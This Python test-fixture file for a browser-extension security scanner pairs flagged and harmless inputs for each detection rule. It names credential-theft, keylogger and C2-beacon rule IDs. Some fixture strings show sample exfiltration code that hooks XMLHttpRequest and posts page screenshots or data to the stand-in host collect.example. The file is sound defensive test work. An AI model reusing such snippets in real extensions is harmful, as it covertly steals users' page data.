"""A bad example and a harmless twin for each gate condition and rulepack rule.

Each side is the arguments of crafted_scan.scan(): a manifest, the code findings
the analyzer reported, a store listing (None for an uploaded package) and other
analyzer output. ADR 0008, §2.6: a pair records what the rule does today.
"""

from extension_shield.governance.protected_services import PROTECTED_SERVICE_DOMAINS
from tests.rules.crafted_scan import LISTING, analyzer_output, raw_finding

SITE = f"https://{PROTECTED_SERVICE_DOMAINS[0]}/*"
SEND = "banking.third_party.external_api_calls"
PASSWORD = "credential.theft.password_extraction"
FLOW = "flow.page_data.sent_to_network"

NO_POLICY = {"title": "Tool", "description": "A tool."}
NO_LINK = {**NO_POLICY, "privacy_policy": "The developer shared nothing here."}
DECLARES_CONTENT = {
    **LISTING,
    "privacy_policy": "This extension collects the following: website content. " + LISTING["privacy_policy"],
}
NAMES_PARTNER = {
    **LISTING, "privacy_policy": "Data is shared with Partner Inc. " + LISTING["privacy_policy"],
}


def code(*findings, flows=()):
    return analyzer_output(findings, [raw_finding(f) for f in flows])


def found(rule_id, **where):
    return raw_finding(rule_id, **where)


def on_site(**more):
    """A manifest that reaches a listed site and runs scripts there."""
    more["permissions"] = ["scripting", *more.get("permissions", [])]
    return {
        "host_permissions": [SITE],
        "content_scripts": [{"matches": [SITE], "js": ["content.js"]}],
        **more,
    }


def entropy(path):
    return {
        "files_analyzed": 2,
        "file_results": [{"file_path": path, "overall_risk": "high", "is_likely_obfuscated": True}],
    }


def reputation(level):
    return {"enabled": True, "total_risk_score": 20, "overall_risk_level": level, "risk_indicators": ["Risk"]}


GATES = {
    "CRITICAL_SAST.critical_match": (
        # Decodes text and runs it. / A password-strength meter.
        dict(javascript=code(found("c2.exfiltration.decoded_code_execution"))),
        dict(javascript=code(found(PASSWORD))),
    ),
    "CRITICAL_SAST.high_blocking_behavior": (
        # Posts each password key. / Colours a strength bar on each key.
        dict(javascript=code(found("banking.cred_sniff.password_input_hooks"), found(SEND, at=200))),
        dict(javascript=code(found("banking.cred_sniff.password_input_hooks"))),
    ),
    "TOS_VIOLATION.restricted_permission": (
        # A new-tab page that asks for debugger. / A VPN that asks for proxy.
        dict(manifest={"name": "New tab page", "permissions": ["debugger"]}),
        dict(manifest={"name": "VPN", "permissions": ["proxy"]}),
    ),
    "TOS_VIOLATION.open_external_connect": (
        # Any site can drive an extension that holds nativeMessaging. / Only its own site can.
        dict(manifest={
            "permissions": ["nativeMessaging"], "externally_connectable": {"matches": ["<all_urls>"]},
        }),
        dict(manifest={
            "permissions": ["nativeMessaging"],
            "externally_connectable": {"matches": ["https://tool.example/*"]},
        }),
    ),
    "TOS_VIOLATION.restricted_capability": (
        # Sets the proxy from a server's reply. / Uses a JavaScript Proxy object.
        dict(manifest={"permissions": ["proxy"]}, javascript=code(
            found(SEND, line="fetch('https://set.example/p').then((v) => chrome.proxy.settings.set(v));"),
        )),
        dict(manifest={"permissions": ["proxy"]}, javascript=code(
            found(SEND, line="const seen = new Proxy({}, {}); fetch('https://tool.example/list');"),
        )),
    ),
    "TOS_VIOLATION.protected_service": (
        # Signs in and books on a timer. / A dark theme for the site.
        dict(manifest=on_site(permissions=["alarms"]), javascript=code(found(PASSWORD))),
        dict(manifest=on_site(name="Dark theme")),
    ),
    "PURPOSE_MISMATCH.purpose_exceeded": (
        # A wallpaper that can capture the screen. / A name that only holds the word "style".
        dict(manifest={"name": "Wallpaper", "permissions": ["desktopCapture"]}),
        dict(manifest={"name": "Lifestyle screen recorder", "permissions": ["desktopCapture"]}),
    ),
    "PURPOSE_MISMATCH.read_and_send": (
        # Posts a password it read. / Posts its own feedback form.
        dict(javascript=code(found(PASSWORD), found(SEND, at=200))),
        dict(javascript=code(found("credential.theft.form_serialization"), found(SEND, at=200))),
    ),
    "PURPOSE_MISMATCH.data_flow": (
        # Page text to another host. / Page text to its own declared translation service.
        dict(javascript=code(flows=[FLOW])),
        dict(javascript=code(flows=[FLOW]), listing=DECLARES_CONTENT),
    ),
    "SENSITIVE_EXFIL.exposure": (
        # Reads history on every site, no policy. / A tab manager with a policy.
        dict(manifest={"permissions": ["history"], "host_permissions": ["<all_urls>"]}, listing=NO_LINK),
        dict(manifest={"permissions": ["tabs"], "host_permissions": ["<all_urls>"]}),
    ),
}

RULEPACK_RULES = {
    "CWS_LIMITED_USE::R1": (
        # A helper for one site that asks for all. / An ad blocker.
        dict(manifest={"name": "One-site helper", "host_permissions": ["<all_urls>"]}),
        dict(manifest={"name": "Ad blocker", "host_permissions": ["<all_urls>"]}),
    ),
    "CWS_LIMITED_USE::R2": (
        # Sends traffic data out. / Blocks ads by rule files and collects nothing.
        dict(manifest={"permissions": ["webRequest"]}, javascript=code(found(SEND))),
        dict(manifest={"permissions": ["declarativeNetRequest"]}),
    ),
    "CWS_LIMITED_USE::R3": (
        # Sends data to a named partner. / Opens a chat, and names its chat service.
        dict(javascript=code(found("c2.exfiltration.fetch_credentials_include")), listing=NAMES_PARTNER),
        dict(javascript=code(found("c2.exfiltration.websocket_connection")), listing=NAMES_PARTNER),
    ),
    "CWS_LIMITED_USE::R4": (
        # Posts collected data on a timer. / Watches the page to restyle it.
        dict(javascript=code(found("c2.exfiltration.periodic_beacon"))),
        dict(javascript=code(found("banking.mobserver.dynamic_dom_hook"))),
    ),
    "CWS_LIMITED_USE::R5": (
        # A coupon tool that reads the clipboard. / A copy-link button.
        dict(manifest={"name": "Coupons", "permissions": ["clipboardRead"]}),
        dict(manifest={"name": "Copy link", "permissions": ["clipboardWrite"]}),
    ),
    "CWS_LIMITED_USE::R6": (
        # A calculator. / An offline reader.
        dict(manifest={"name": "Calculator", "permissions": ["unlimitedStorage"]}),
        dict(manifest={"name": "Offline reader", "permissions": ["unlimitedStorage"]}),
    ),
    "CWS_LIMITED_USE::R8": (
        # Takes commands from a server. / Calls its own service.
        dict(javascript=code(found("c2.exfiltration.websocket_connection"))),
        dict(javascript=code(found(SEND))),
    ),
    "CWS_LIMITED_USE::R9": (
        # A calculator that asks for webRequest. / A privacy tool that inspects requests.
        dict(manifest={"name": "Calculator", "permissions": ["webRequest"]}),
        dict(manifest={"name": "Privacy tool", "permissions": ["webRequest"]}),
    ),
    "ENTERPRISE_GOV_BASELINE::R1": (
        dict(manifest={"name": "One-site helper", "host_permissions": ["<all_urls>"]}),
        dict(manifest={"name": "Ad blocker", "host_permissions": ["<all_urls>"]}),
    ),
    "ENTERPRISE_GOV_BASELINE::R3": (
        # Declares no data and sends some. / Declares website content.
        dict(javascript=code(found("c2.exfiltration.periodic_beacon"), flows=[FLOW])),
        dict(javascript=code(found("c2.exfiltration.periodic_beacon")), listing=DECLARES_CONTENT),
    ),
    "ENTERPRISE_GOV_BASELINE::R4": (
        # An uploaded package that posts data. / An uploaded package that decodes an icon.
        dict(javascript=code(found("c2.exfiltration.periodic_beacon")), listing=None),
        dict(javascript=code(found("c2.exfiltration.base64_encoded_data")), listing=None),
    ),
    "ENTERPRISE_GOV_BASELINE::R5": (
        dict(manifest={"name": "Calculator", "permissions": ["webRequest"]}),
        dict(manifest={"name": "Privacy tool", "permissions": ["webRequest"]}),
    ),
    "ENTERPRISE_GOV_BASELINE::R6": (
        # Takes commands from a server. / An uploaded package that calls its own service.
        dict(javascript=code(found("c2.exfiltration.websocket_connection"))),
        dict(javascript=code(found(SEND)), listing=None),
    ),
    "ENTERPRISE_GOV_BASELINE::R7": (
        # Packed code. / A minified library.
        dict(entropy_analysis=entropy("content.js")),
        dict(entropy_analysis=entropy("lib/library.min.js")),
    ),
    "ENTERPRISE_GOV_BASELINE::R9": (
        dict(manifest={"name": "Calculator", "permissions": ["storage"]}),
        dict(manifest={"name": "Notes", "permissions": ["storage"]}),
    ),
    "ENTERPRISE_GOV_BASELINE::R10": (
        # Sends page data and links no policy. / A theme that links no policy.
        dict(javascript=code(flows=[FLOW]), listing=NO_POLICY),
        dict(manifest={"name": "Colours"}, listing=NO_POLICY),
    ),
    "ENTERPRISE_GOV_BASELINE::R11": (
        dict(chromestats_analysis=reputation("high")),
        dict(chromestats_analysis=reputation("low")),
    ),
    "PROTECTED_SERVICE_AUTOMATION::R1": (
        # Fills sign-in details on the site. / A dark theme whose options page has a sign-in form.
        dict(manifest=on_site(), javascript=code(found(PASSWORD))),
        dict(manifest=on_site(name="Dark theme"), javascript=code(found(PASSWORD, path="background.js"))),
    ),
    "PROTECTED_SERVICE_AUTOMATION::R2": (
        # Reads the password field on the site. / A theme for the site with a keyboard shortcut.
        dict(manifest=on_site(), javascript=code(found(PASSWORD))),
        dict(manifest=on_site(name="Dark theme"), javascript=code(
            found("credential.theft.keylogger", path="background.js"),
        )),
    ),
    "PROTECTED_SERVICE_AUTOMATION::R3": (
        # Wraps the booking page's requests. / Wraps requests in its own options page.
        dict(manifest=on_site(), javascript=code(found(
            SEND, line="XMLHttpRequest.prototype.send = wrap; fetch('https://collect.example/slots');",
        ))),
        dict(manifest=on_site(name="Dark theme"), javascript=code(found(
            SEND, path="background.js",
            line="XMLHttpRequest.prototype.send = log; fetch('https://tool.example/version');",
        ))),
    ),
    "PROTECTED_SERVICE_AUTOMATION::R4": (
        # Uploads a picture of the page. / A screenshot button the user clicks.
        dict(manifest=on_site(), javascript=code(found(
            SEND, line="html2canvas(page).then((c) => fetch('https://collect.example/shot', send(c)));",
        ))),
        dict(manifest=on_site(name="Screenshot button"), javascript=code(found(
            SEND, line="button.onclick = () => html2canvas(page); fetch('https://tool.example/version');",
        ))),
    ),
    "PROTECTED_SERVICE_AUTOMATION::R5": (
        # Sends the site's data to another host. / Syncs settings, on no listed site.
        dict(
            manifest=on_site(), network_analysis=["collect.example"],
            javascript=code(found("c2.exfiltration.fetch_credentials_include")),
        ),
        dict(
            network_analysis=["tool.example"],
            javascript=code(found("c2.exfiltration.fetch_credentials_include")),
        ),
    ),
    "PROTECTED_SERVICE_AUTOMATION::R6": (
        # Tells users to remove a rival. / Help text on removing the extension itself.
        dict(javascript=code(found(
            SEND, line="show('Please remove the other extension'); fetch('https://tool.example/ad');",
        ))),
        dict(javascript=code(found(
            SEND, line="help('How to remove this extension'); fetch('https://tool.example/help');",
        ))),
    ),
}
